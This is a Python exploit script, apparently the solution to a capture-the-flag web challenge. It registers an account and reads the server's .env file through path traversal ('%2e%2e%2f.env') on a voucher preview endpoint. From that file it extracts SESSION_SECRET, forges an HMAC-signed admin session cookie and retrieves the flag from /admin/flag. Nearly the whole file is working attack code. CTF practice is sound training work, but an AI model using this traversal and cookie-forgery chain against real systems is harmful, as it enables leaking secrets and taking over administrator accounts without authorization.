#!/usr/bin/env python3
import base64
import hashlib
import hmac
import json
import random
import re
import string
import time

import requests

BASE_URL = "http://127.0.0.1:23"


def b64url_no_pad(data: bytes) -> str:
  return base64.urlsafe_b64encode(data).decode().rstrip("=")


def forge_cookie(secret: str) -> str:
  payload = {
    "uid": 1,
    "username": "amil_admin",
    "role": "admin",
    "iat": int(time.time() * 1000),
  }
  payload_b64 = b64url_no_pad(json.dumps(payload, separators=(",", ":")).encode())
  signature = hmac.new(secret.encode(), payload_b64.encode(), hashlib.sha256).hexdigest()
  return f"{payload_b64}.{signature}"


def main() -> None:
  session = requests.Session()

  suffix = "".join(random.choice(string.ascii_lowercase + string.digits) for _ in range(8))
  username = f"relawan_{suffix}"
  password = "ctfpass123"

  register_response = session.post(
    f"{BASE_URL}/register",
    data={"username": username, "password": password},
    allow_redirects=True,
    timeout=10,
  )
  register_response.raise_for_status()

  leak_response = session.get(
    f"{BASE_URL}/api/voucher/preview",
    params={"template": "%2e%2e%2f.env"},
    timeout=10,
  )
  leak_response.raise_for_status()

  match = re.search(r"^SESSION_SECRET=(.+)$", leak_response.text, re.MULTILINE)
  if not match:
    raise RuntimeError("SESSION_SECRET tidak ditemukan dari leak .env")

  session_secret = match.group(1).strip()
  forged = forge_cookie(session_secret)

  session.cookies.set("voucher_session", forged)

  flag_response = session.get(f"{BASE_URL}/admin/flag", timeout=10)
  flag_response.raise_for_status()

  flag_match = re.search(r"RAMADHAN\{[^<\n]+\}", flag_response.text)
  if not flag_match:
    raise RuntimeError("Flag tidak ditemukan, cek BASE_URL atau payload")

  print(f"[+] FLAG: {flag_match.group(0)}")


if __name__ == "__main__":
  main()
